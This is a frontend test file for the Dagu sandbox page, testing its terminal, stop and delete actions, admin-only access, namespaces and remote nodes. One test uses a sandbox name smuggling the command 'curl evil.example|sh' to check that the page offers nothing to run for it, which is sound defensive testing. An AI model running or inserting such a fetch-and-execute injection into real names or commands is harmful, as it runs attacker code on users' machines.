// Copyright The Dagu Authors
// SPDX-License-Identifier: GPL-3.0-or-later

import { act, render, screen, waitFor, within } from '@testing-library/react';
import React from 'react';
import userEvent from '@/test/userEvent';
import {
  MemoryRouter,
  Route,
  Routes,
  useLocation,
  type InitialEntry,
} from 'react-router-dom';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { parse } from 'yaml';
import { SandboxState, UserRole, type components } from '@/api/v1/schema';
import { NamespaceLinkSync } from '@/components/namespace/NamespaceLinkSync';
import { AppBarContext } from '@/contexts/AppBarContext';
import {
  NamespaceContext,
  type NamespaceContextValue,
} from '@/contexts/NamespaceContext';
import { useClient, useQuery } from '@/hooks/api';
import { stringToBase64 } from '@/features/terminal/encoding';
import SandboxesPage from '../..';
import { createState } from '../../paths';
import SandboxPage from '..';

vi.mock('@/hooks/api', () => ({ useQuery: vi.fn(), useClient: vi.fn() }));
vi.mock('@/components/ui/simple-toast', () => ({
  useSimpleToast: () => ({ showToast: vi.fn() }),
}));
vi.mock('@xterm/xterm', () => ({
  Terminal: class {
    cols = 80;
    rows = 24;
    options = {};
    loadAddon() {}
    open() {}
    focus() {}
    onData() {
      return { dispose() {} };
    }
    onBinary() {
      return { dispose() {} };
    }
    write() {}
    dispose() {}
  },
}));
vi.mock('@xterm/addon-fit', () => ({
  FitAddon: class {
    fit() {}
  },
}));
vi.mock('@xterm/addon-web-links', () => ({ WebLinksAddon: class {} }));
vi.mock('@/contexts/UserPreference', () => ({
  useResolvedTheme: () => 'light',
}));
const session = vi.hoisted(() => ({
  role: 'admin' as string,
  terminalEnabled: true,
}));
vi.mock('@/contexts/AuthContext', () => ({
  useAuth: () => ({ user: { username: 'alice', role: session.role } }),
  useIsAdmin: () => session.role === 'admin',
}));
vi.mock('@/contexts/ConfigContext', () => ({
  useConfig: () => ({
    basePath: '',
    authMode: 'builtin',
    terminalEnabled: session.terminalEnabled,
    permissions: { runDags: true },
  }),
}));

const useQueryMock = useQuery as unknown as ReturnType<typeof vi.fn>;
const useClientMock = useClient as unknown as ReturnType<typeof vi.fn>;

type Sandbox = components['schemas']['Sandbox'];

function sandbox(name: string, overrides: Partial<Sandbox> = {}): Sandbox {
  return {
    namespace: 'default',
    name,
    state: SandboxState.stopped,
    image: 'node:26',
    digest: 'sha256:abc',
    size: 0,
    kept: false,
    uses: [],
    ...overrides,
  };
}

// The sandboxes that the server lists, and the client that reads them and
// stops and deletes them. A change of them shows once a page reads them
// again with mutate, or puts what it read with mutate.
function answer(sandboxes: Sandbox[]) {
  const server = { sandboxes, rerenders: new Set<() => void>() };
  const read = () => ({ sandboxes: server.sandboxes });
  const mutate = vi.fn(async (data?: { sandboxes: Sandbox[] }) => {
    if (data) server.sandboxes = data.sandboxes;
    for (const rerender of server.rerenders) rerender();
    return read();
  });
  useQueryMock.mockImplementation((path: string) => {
    const [, rerender] = React.useReducer((count: number) => count + 1, 0);
    if (path !== '/sandboxes') {
      return { data: { missing: [] }, mutate: vi.fn() };
    }
    server.rerenders.add(rerender);
    return { data: read(), mutate };
  });
  const client = {
    GET: vi.fn(async () => ({ data: read() })),
    POST: vi.fn(),
    DELETE: vi.fn(),
  };
  useClientMock.mockReturnValue(client);
  return {
    mutate,
    client,
    set(next: Sandbox[]) {
      server.sandboxes = next;
    },
  };
}

type Socket = {
  url: string;
  readyState: number;
  send: () => void;
  close: () => void;
  onopen: (() => void) | null;
  onmessage: ((event: { data: string }) => void) | null;
  onclose: ((event: { code: number }) => void) | null;
};

// Records each WebSocket of a terminal that the page opens.
function recordSockets(): Socket[] {
  const sockets: Socket[] = [];
  vi.stubGlobal(
    'WebSocket',
    Object.assign(
      vi.fn(function (url: string) {
        const socket: Socket = {
          url,
          readyState: 0,
          send: vi.fn(),
          close: vi.fn(),
          onopen: null,
          onmessage: null,
          onclose: null,
        };
        sockets.push(socket);
        return socket;
      }),
      { CONNECTING: 0, OPEN: 1 }
    )
  );
  return sockets;
}

function socketQuery(socket: Socket | undefined): string {
  return socket ? new URL(socket.url).search : '';
}

const namespacesOn = {
  enabled: true,
  namespace: 'default',
  namespaces: ['default', 'team'].map(
    (name) =>
      ({
        name,
        displayName: name,
        state: 'active',
        role: UserRole.admin,
      }) as never
  ),
} as Partial<NamespaceContextValue>;

function renderPage(
  entry: InitialEntry,
  {
    remoteNode = 'local',
    namespaces,
  }: { remoteNode?: string; namespaces?: Partial<NamespaceContextValue> } = {}
) {
  const routes = (
    <Routes>
      <Route path="/sandboxes" element={<p>Sandboxes list</p>} />
      <Route
        path="/sandboxes/:name"
        element={
          <>
            <SandboxPage />
            <LocationProbe />
          </>
        }
      />
    </Routes>
  );
  const tree = (node: string) => (
    <MemoryRouter initialEntries={[entry]}>
      <AppBarContext.Provider
        value={{ setTitle: vi.fn(), selectedRemoteNode: node } as never}
      >
        {namespaces ? (
          <NamespaceContext.Provider
            value={namespaces as NamespaceContextValue}
          >
            {routes}
          </NamespaceContext.Provider>
        ) : (
          routes
        )}
      </AppBarContext.Provider>
    </MemoryRouter>
  );
  const view = render(tree(remoteNode));
  // Picks another node in the app bar.
  return { selectNode: (node: string) => view.rerender(tree(node)) };
}

// The node of the last read of the sandboxes.
function listedNode(): unknown {
  const calls = useQueryMock.mock.calls.filter(
    (call: unknown[]) => call[0] === '/sandboxes'
  );
  return calls[calls.length - 1]?.[1]?.params?.query?.remoteNode;
}

// Shows the state of the history entry, which a reload opens again.
function LocationProbe() {
  const location = useLocation();
  return <output aria-label="state">{JSON.stringify(location.state)}</output>;
}

// The routes of the app, which mount a page anew in another namespace, with
// the selection of the namespace that a link names.
function renderApp(entry: InitialEntry) {
  function App() {
    const [namespace, setNamespace] = React.useState('default');
    const value = {
      ...namespacesOn,
      loaded: true,
      error: null,
      namespace,
      selectNamespace: setNamespace,
      refresh: vi.fn(),
    } as NamespaceContextValue;
    return (
      <NamespaceContext.Provider value={value}>
        <NamespaceLinkSync />
        <Routes key={namespace}>
          <Route path="/sandboxes" element={<SandboxesPage />} />
          <Route path="/sandboxes/:name" element={<SandboxPage />} />
        </Routes>
      </NamespaceContext.Provider>
    );
  }
  render(
    <MemoryRouter initialEntries={[entry]}>
      <AppBarContext.Provider
        value={{ setTitle: vi.fn(), selectedRemoteNode: 'local' } as never}
      >
        <App />
      </AppBarContext.Provider>
    </MemoryRouter>
  );
}

describe('SandboxPage', () => {
  beforeEach(() => {
    useQueryMock.mockReset();
    useClientMock.mockReset();
    session.role = UserRole.admin;
    session.terminalEnabled = true;
  });

  afterEach(() => {
    vi.useRealTimers();
    vi.unstubAllGlobals();
  });

  it('shows the sandbox, the YAML that uses it, and opens its terminal on a click', async () => {
    answer([
      sandbox('dev', {
        namespace: 'team',
        image: 'ubuntu:24.04',
        uses: [
          {
            dagName: 'etl',
            dagRunName: 'etl',
            dagRunId: 'run-1',
            stepName: 'build',
          },
        ],
      }),
    ]);
    const sockets = recordSockets();
    renderPage('/sandboxes/dev?namespace=team', { namespaces: namespacesOn });

    expect(screen.getByRole('heading', { name: 'dev' })).toBeVisible();
    expect(screen.getByText('Stopped')).toBeVisible();
    expect(screen.getByRole('link', { name: 'etl / build' })).toHaveAttribute(
      'href',
      '/dags/etl?remoteNode=local&run=run-1&step=build&namespace=team'
    );
    expect(
      screen.getByText('sandbox: { name: "dev", image: "ubuntu:24.04" }')
    ).toBeVisible();
    // A look at the page never starts or keeps the sandbox.
    expect(sockets).toEqual([]);
    expect(
      screen.getByText(
        'Dagu then keeps this sandbox until a person deletes it.'
      )
    ).toBeVisible();

    await userEvent.click(
      screen.getByRole('button', { name: 'Open terminal' })
    );
    expect(socketQuery(sockets[0])).toBe(
      '?sandbox=dev&namespace=team&image=ubuntu%3A24.04'
    );
  });

  it('makes the sandbox that the dialog asked for and shows it once it runs', () => {
    vi.useFakeTimers();
    const server = answer([]);
    const sockets = recordSockets();
    renderPage({ pathname: '/sandboxes/dev', state: createState('alpine:3') });

    expect(socketQuery(sockets[0])).toBe('?sandbox=dev&image=alpine%3A3');
    expect(screen.getByText('Not created yet')).toBeVisible();
    // A reload of the page opens no terminal again.
    expect(screen.getByRole('status', { name: 'state' })).toHaveTextContent(
      'null'
    );

    const socket = sockets[0]!;
    act(() => {
      socket.readyState = 1;
      socket.onopen?.();
      socket.onmessage?.({
        data: JSON.stringify({ type: 'output', data: stringToBase64('$ ') }),
      });
    });
    server.set([sandbox('dev', { state: SandboxState.running, kept: true })]);
    act(() => vi.advanceTimersByTime(500));

    expect(server.mutate).toHaveBeenCalledTimes(1);
    expect(screen.getByText('Running')).toBeVisible();
    expect(screen.getByText('Kept')).toBeVisible();
  });

  it('offers to change the image after the sandbox could not be made', async () => {
    answer([]);
    const sockets = recordSockets();
    renderPage({ pathname: '/sandboxes/dev', state: createState('nope:1') });

    const socket = sockets[0]!;
    act(() => {
      socket.readyState = 1;
      socket.onopen?.();
      socket.onmessage?.({
        data: JSON.stringify({
          type: 'error',
          data: 'Failed to start shell: pull nope:1: not found',
        }),
      });
      socket.readyState = 3;
      socket.onclose?.({ code: 1006 });
    });
    expect(screen.getByRole('alert')).toHaveTextContent(
      'Failed to start shell: pull nope:1: not found'
    );

    await userEvent.click(screen.getByRole('button', { name: 'Try again' }));
    const dialog = screen.getByRole('dialog', { name: 'New sandbox' });
    expect(within(dialog).getByLabelText('Name')).toHaveValue('dev');
    const image = within(dialog).getByLabelText('Image');
    expect(image).toHaveValue('nope:1');
    await userEvent.clear(image);
    await userEvent.type(image, 'alpine:3');
    await userEvent.click(
      within(dialog).getByRole('button', { name: 'Create' })
    );
    await waitFor(() =>
      expect(socketQuery(sockets[1])).toBe('?sandbox=dev&image=alpine%3A3')
    );
  });

  // The server refuses a stop or a deletion while a shell is open in the
  // sandbox.
  it('stops the sandbox once the person closed its terminal', async () => {
    const server = answer([
      sandbox('dev', { state: SandboxState.running, kept: true }),
    ]);
    server.client.POST.mockResolvedValue({});
    const sockets = recordSockets();
    renderPage('/sandboxes/dev');

    await userEvent.click(
      screen.getByRole('button', { name: 'Open terminal' })
    );
    expect(screen.getByRole('button', { name: 'Stop' })).toBeDisabled();
    expect(
      screen.getByText('Close the terminal to stop or delete the sandbox.')
    ).toBeVisible();
    await userEvent.click(screen.getByRole('button', { name: 'Close' }));
    act(() => sockets[0]!.onclose?.({ code: 1000 }));
    expect(server.mutate).toHaveBeenCalledTimes(1);
    expect(screen.getByRole('button', { name: 'Open terminal' })).toBeVisible();

    await userEvent.click(screen.getByRole('button', { name: 'Stop' }));
    await userEvent.click(
      within(
        screen.getByRole('dialog', { name: 'Stop sandbox dev' })
      ).getByRole('button', { name: 'Stop' })
    );
    expect(server.client.POST).toHaveBeenCalledWith(
      '/sandboxes/{namespace}/{name}/stop',
      {
        params: {
          path: { namespace: 'default', name: 'dev' },
          query: { remoteNode: 'local' },
        },
      }
    );
    await waitFor(() => expect(server.mutate).toHaveBeenCalledTimes(2));
  });

  it('returns to the list after the deletion', async () => {
    answer([sandbox('dev')]).client.DELETE.mockResolvedValue({});
    renderPage('/sandboxes/dev');

    await userEvent.click(screen.getByRole('button', { name: 'Delete' }));
    await userEvent.click(
      within(
        screen.getByRole('dialog', { name: 'Delete sandbox dev' })
      ).getByRole('button', { name: 'Delete' })
    );

    expect(await screen.findByText('Sandboxes list')).toBeVisible();
  });

  // A link from elsewhere never makes a sandbox without a click.
  it('offers to make a sandbox of a name that has none', async () => {
    answer([sandbox('dev', { namespace: 'team' })]);
    const sockets = recordSockets();
    renderPage('/sandboxes/dev?namespace=default', {
      namespaces: namespacesOn,
    });

    expect(
      screen.getByRole('heading', { name: 'No sandbox named dev' })
    ).toBeVisible();
    expect(
      screen.getByText('The namespace default has no sandbox of this name.')
    ).toBeVisible();
    expect(sockets).toEqual([]);

    await userEvent.click(
      screen.getByRole('button', { name: 'Create sandbox dev' })
    );
    await userEvent.click(
      within(screen.getByRole('dialog', { name: 'New sandbox' })).getByRole(
        'button',
        { name: 'Create' }
      )
    );
    await waitFor(() =>
      expect(socketQuery(sockets[0])).toBe('?sandbox=dev&namespace=default')
    );
  });

  it('gives the command of the shell where the web terminal cannot open it', () => {
    answer([sandbox('dev')]);
    renderPage('/sandboxes/dev', { remoteNode: 'edge-1' });

    expect(screen.queryByRole('button', { name: 'Open terminal' })).toBeNull();
    expect(screen.getByText('dagu sandbox shell dev')).toBeVisible();
    expect(screen.getAllByText('edge-1')[0]?.parentElement).toHaveTextContent(
      'The web terminal opens shells on this server, not on edge-1. On the host of edge-1, run:'
    );
  });

  // A link names the node of its sandbox, as from a run of this server
  // while the app bar selects another node. Picking a node in the app bar
  // after that is newer than the link.
  it('shows the sandbox of the node that its address names', async () => {
    answer([sandbox('dev')]);
    const { selectNode } = renderPage('/sandboxes/dev?remoteNode=local', {
      remoteNode: 'edge-1',
    });

    expect(listedNode()).toBe('local');
    expect(screen.getByRole('button', { name: 'Open terminal' })).toBeVisible();
    expect(
      screen.getByRole('link', { name: 'Back to sandboxes' })
    ).toHaveAttribute('href', '/sandboxes?remoteNode=local');

    act(() => selectNode('edge-2'));

    await waitFor(() => expect(listedNode()).toBe('edge-2'));
    expect(screen.queryByRole('button', { name: 'Open terminal' })).toBeNull();
    expect(screen.getByText('dagu sandbox shell dev')).toBeVisible();
  });

  // A step may make the sandbox while the person fills in the dialog.
  it('keeps what the dialog holds when the sandbox appears', async () => {
    const server = answer([]);
    renderPage('/sandboxes/dev');

    await userEvent.click(
      screen.getByRole('button', { name: 'Create sandbox dev' })
    );
    await userEvent.type(
      within(
        screen.getByRole('dialog', { name: 'New sandbox' })
      ).getByLabelText('Image'),
      'alpine:3'
    );
    server.set([sandbox('dev')]);
    await act(() => server.mutate());

    expect(screen.getByText('Stopped')).toBeVisible();
    const dialog = screen.getByRole('dialog', { name: 'New sandbox' });
    expect(within(dialog).getByLabelText('Image')).toHaveValue('alpine:3');
    expect(within(dialog).getByRole('alert')).toHaveTextContent(
      'A sandbox of this name exists.'
    );
  });

  it('shows a sandbox of a deleted namespace without a shell or YAML', () => {
    const deletedNamespaceId = '0b6d1a3e-5c1f-4e7a-9d0b-2f8c1e6a7b3d';
    answer([
      sandbox('dev', { namespace: 'team' }),
      sandbox('dev', { namespace: 'team', deletedNamespaceId, image: 'old:1' }),
    ]);
    renderPage(`/sandboxes/dev?deletedNamespace=${deletedNamespaceId}`, {
      namespaces: namespacesOn,
    });

    expect(screen.getByText('old:1')).toBeVisible();
    expect(screen.getByText('Deleted')).toBeVisible();
    expect(screen.queryByRole('region', { name: 'Terminal' })).toBeNull();
    expect(screen.queryByText(/sandbox: \{/)).toBeNull();
  });

  // YAML reads such a name as no text, which the field sandbox refuses.
  it.each(['123', 'true', 'null'])(
    'gives YAML that reads the name %s as a text',
    (name) => {
      answer([sandbox(name)]);
      renderPage(`/sandboxes/${name}`);

      const yaml = screen.getByText(/^sandbox: /).textContent ?? '';
      expect(parse(yaml)).toEqual({ sandbox: { name, image: 'node:26' } });
    }
  );

  // An address can hold what no sandbox is called, such as a command that
  // the newline at its end would run once pasted.
  it.each([false, true])(
    'offers nothing to run or make for a name that no sandbox can have (web terminal on: %s)',
    (terminalEnabled) => {
      session.terminalEnabled = terminalEnabled;
      answer([]);
      const sockets = recordSockets();
      renderPage(
        '/sandboxes/x%3Bcurl%20evil.example%7Csh%0A?namespace=default',
        {
          namespaces: namespacesOn,
        }
      );

      expect(
        screen.getByRole('heading', { name: /^No sandbox named x;curl/ })
      ).toBeVisible();
      expect(
        screen.getByText(
          'Names of sandboxes have 1 to 63 lowercase letters, digits, and -, starting with a letter or a digit.'
        )
      ).toBeVisible();
      expect(screen.queryByText(/dagu sandbox shell/)).toBeNull();
      expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
      expect(sockets).toEqual([]);
    }
  );

  // Only an admin makes a sandbox or opens a shell in one (Spec 117).
  it('opens no terminal for a user who is not an admin', () => {
    session.role = UserRole.operator;
    answer([sandbox('dev', { state: SandboxState.running, kept: true })]);
    const sockets = recordSockets();
    renderPage({ pathname: '/sandboxes/dev', state: createState('') });

    expect(screen.getByRole('heading', { name: 'dev' })).toBeVisible();
    expect(screen.queryByRole('region', { name: 'Terminal' })).toBeNull();
    expect(sockets).toEqual([]);
  });

  it('offers a user who is not an admin no sandbox to make', () => {
    session.role = UserRole.operator;
    answer([]);
    renderPage('/sandboxes/dev');

    expect(
      screen.getByRole('heading', { name: 'No sandbox named dev' })
    ).toBeVisible();
    expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
    expect(screen.queryByText(/dagu sandbox shell/)).toBeNull();
  });

  it('offers no sandbox to make in a namespace that the user cannot see', () => {
    answer([]);
    renderPage('/sandboxes/dev?namespace=team', {
      namespaces: {
        ...namespacesOn,
        namespaces: namespacesOn.namespaces?.slice(0, 1),
      },
    });

    expect(
      screen.getByText('The namespace team has no sandbox of this name.')
    ).toBeVisible();
    expect(screen.queryByRole('button', { name: /Create/ })).toBeNull();
  });

  // The routes of the app mount a page anew in another namespace, which
  // would end the terminal that the page opened first.
  it('opens the terminal of a sandbox made in another namespace once', async () => {
    answer([]);
    const sockets = recordSockets();
    renderApp('/sandboxes');

    await userEvent.click(screen.getByRole('button', { name: 'New sandbox' }));
    const dialog = screen.getByRole('dialog', { name: 'New sandbox' });
    await userEvent.type(within(dialog).getByLabelText('Name'), 'dev');
    await userEvent.click(
      within(dialog).getByRole('combobox', { name: 'Namespace' })
    );
    await userEvent.click(screen.getByRole('option', { name: 'team' }));
    await userEvent.click(
      within(dialog).getByRole('button', { name: 'Create' })
    );

    expect(await screen.findByRole('heading', { name: 'dev' })).toBeVisible();
    expect(sockets.map(socketQuery)).toEqual(['?sandbox=dev&namespace=team']);
    expect(sockets[0]?.close).not.toHaveBeenCalled();
  });
});
